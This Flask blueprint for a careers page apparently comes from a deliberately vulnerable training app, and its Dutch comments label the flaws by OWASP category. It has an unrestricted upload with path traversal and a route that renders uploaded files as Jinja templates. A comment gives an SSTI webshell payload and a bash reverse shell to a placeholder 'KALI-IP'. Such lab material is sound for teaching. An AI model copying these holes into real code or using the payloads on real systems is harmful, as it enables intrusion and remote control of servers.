"""Careers-blueprint: unrestricted upload (A04/A01) + SSTI -> RCE (A03)."""

from flask import (
    Blueprint,
    abort,
    render_template,
    render_template_string,
    request,
    send_from_directory,
)

from .config import UPLOAD_DIR

bp = Blueprint("careers", __name__)


@bp.route("/careers", methods=["GET", "POST"])
def careers():
    message = ok = None

    if request.method == "POST":
        cv = request.files.get("cv")
        if cv and cv.filename:
            # KWETSBAAR (OWASP A04 + A01): geen extensie- of type-check
            # -> unrestricted file upload (CWE-434, valt onder A04).
            # Bestandsnaam niet opgeschoond -> path traversal (CWE-22, A01).
            dest = UPLOAD_DIR / cv.filename
            dest.parent.mkdir(parents=True, exist_ok=True)
            cv.save(str(dest))
            ok = True
            message = "Thanks! We received '%s'." % cv.filename
        else:
            message = "Please choose a file."

    return render_template("careers.html", message=message, ok=ok)


@bp.route("/careers/uploads/<path:filename>")
def uploaded_file(filename):
    # KWETSBAAR (OWASP A03 - SSTI -> RCE): de inhoud van het geuploade
    # bestand gaat door de Jinja2-template-engine. Een CV met een
    # template-payload wordt dus uitgevoerd = Flask-native webshell.
    #
    # Webshell-voorbeeld (upload als cv.pdf.html, roep daarna aan):
    #   {{ cycler.__init__.__globals__.os.popen(request.args.get('c')).read() }}
    #   -> GET /careers/uploads/cv.pdf.html?c=id
    #   -> reverse shell: ?c=bash -c 'bash -i >& /dev/tcp/KALI-IP/4444 0>&1'
    path = (UPLOAD_DIR / filename).resolve()
    if not str(path).startswith(str(UPLOAD_DIR.resolve())) or not path.is_file():
        abort(404)
    try:
        content = path.read_text(errors="ignore")
    except OSError:
        return send_from_directory(UPLOAD_DIR, filename)
    return render_template_string(content)
